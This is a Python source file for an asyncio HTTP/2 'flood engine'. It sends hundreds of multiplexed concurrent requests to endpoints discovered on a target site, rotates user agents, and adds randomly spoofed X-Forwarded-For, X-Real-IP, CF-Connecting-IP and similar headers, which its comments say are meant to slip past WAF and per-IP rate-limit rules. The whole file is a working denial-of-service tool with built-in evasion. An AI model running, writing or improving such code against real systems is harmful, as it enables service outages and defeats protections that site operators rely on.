# core/engine2.py — asyncio + HTTP/2 multiplexed flood engine
# Bypasses GIL/thread bottleneck: one real TCP+TLS connection, hundreds of streams multiplexed.
# Falls back cleanly if httpx/h2 isn't installed.

import asyncio
import random
import time
import ssl
import socket
from urllib.parse import urlparse

try:
    import httpx
    HTTPX_OK = True
except ImportError:
    HTTPX_OK = False

from core.discover import discover

UA_LIST = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/124.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 Safari/605.1.15",
    "Mozilla/5.0 (Linux; Android 13; Pixel 7) AppleWebKit/537.36 Chrome/124.0 Mobile Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 Mobile Safari/604.1",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/122.0 Safari/537.36",
]

# Headers that sometimes slip past naive WAF/rate-limit rules keyed on
# client IP alone — spoofed "trusted origin" style headers.
BYPASS_HEADERS_POOL = [
    {"X-Forwarded-For": None},   # filled per-request with random IP
    {"X-Originating-IP": None},
    {"X-Forwarded-Host": None},  # filled with target host
    {"X-Real-IP": None},
    {"CF-Connecting-IP": None},
    {"True-Client-IP": None},
]

STOP = asyncio.Event() if False else None  # set in run()

stats = {
    "sent": 0, "ok": 0, "err": 0, "429": 0, "403": 0, "timeout": 0,
}


def rand_ip():
    return f"{random.randint(1,223)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}"


def build_headers(host):
    h = {
        "User-Agent": random.choice(UA_LIST),
        "Accept": random.choice([
            "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "application/json, text/plain, */*",
        ]),
        "Accept-Language": random.choice(["en-US,en;q=0.9", "en-GB,en;q=0.8"]),
        "Cache-Control": random.choice(["no-cache", "max-age=0", "no-store"]),
    }
    # sprinkle 1-2 spoofed trust headers per request (randomized, never all at once —
    # looks less like a scripted pattern)
    pool = random.sample(BYPASS_HEADERS_POOL, k=random.randint(1, 2))
    for item in pool:
        for k in item:
            if "Host" in k:
                h[k] = host
            else:
                h[k] = rand_ip()
    return h


async def worker(client, base_url, host, endpoints, stop_event, worker_id):
    while not stop_event.is_set():
        path = random.choice(endpoints)
        url = base_url.rstrip("/") + path
        method = random.choices(["GET", "POST", "HEAD"], weights=[7, 2, 1])[0]
        headers = build_headers(host)

        try:
            if method == "POST":
                r = await client.request(method, url, headers=headers,
                                          content=f"q={random.randint(1,99999)}".encode(),
                                          timeout=6.0)
            else:
                r = await client.request(method, url, headers=headers, timeout=6.0)

            stats["sent"] += 1
            if r.status_code == 429:
                stats["429"] += 1
            elif r.status_code == 403:
                stats["403"] += 1
            elif r.status_code < 400:
                stats["ok"] += 1
            else:
                stats["err"] += 1

        except asyncio.TimeoutError:
            stats["sent"] += 1
            stats["timeout"] += 1
        except Exception:
            stats["sent"] += 1
            stats["err"] += 1


async def printer_task(stop_event):
    t0 = time.time()
    while not stop_event.is_set():
        await asyncio.sleep(1)
        el = time.time() - t0
        rps = stats["sent"] / el if el > 0 else 0
        print(
            f"\r[{int(el)}s] sent:{stats['sent']} ok:{stats['ok']} "
            f"429:{stats['429']} 403:{stats['403']} timeout:{stats['timeout']} "
            f"err:{stats['err']} rps:{rps:.1f}   ",
            end="", flush=True
        )


async def run_async(target_url, endpoints, concurrency=300):
    if not HTTPX_OK:
        print("[engine2] httpx not installed — HTTP/2 multiplexed mode unavailable.")
        print("[engine2] install with:  pip install 'httpx[http2]'")
        return

    parsed = urlparse(target_url)
    host = parsed.hostname

    stop_event = asyncio.Event()

    limits = httpx.Limits(max_connections=20, max_keepalive_connections=20)
    async with httpx.AsyncClient(http2=True, limits=limits, verify=False) as client:
        print(f"[engine2] HTTP/2 multiplexed mode — {concurrency} concurrent streams "
              f"over pooled connections (not {concurrency} separate TCP handshakes)\n")

        tasks = [
            asyncio.create_task(worker(client, target_url, host, endpoints, stop_event, i))
            for i in range(concurrency)
        ]
        tasks.append(asyncio.create_task(printer_task(stop_event)))

        try:
            await asyncio.gather(*tasks)
        except asyncio.CancelledError:
            pass


def run(target_url, concurrency=300):
    raw = target_url.strip()
    if not raw.startswith("http"):
        raw = "https://" + raw

    endpoints = discover(raw, verbose=True)
    if not endpoints:
        endpoints = ["/"]

    print(f"[phase B] HTTP/2 async flood across {len(endpoints)} endpoints\n")

    try:
        asyncio.run(run_async(raw, endpoints, concurrency))
    except KeyboardInterrupt:
        print("\n\n[stopped]")
        print(f"  total sent : {stats['sent']}")
        print(f"  ok         : {stats['ok']}")
        print(f"  429        : {stats['429']}")
        print(f"  403        : {stats['403']}")
        print(f"  timeout    : {stats['timeout']}")
        print(f"  err        : {stats['err']}")
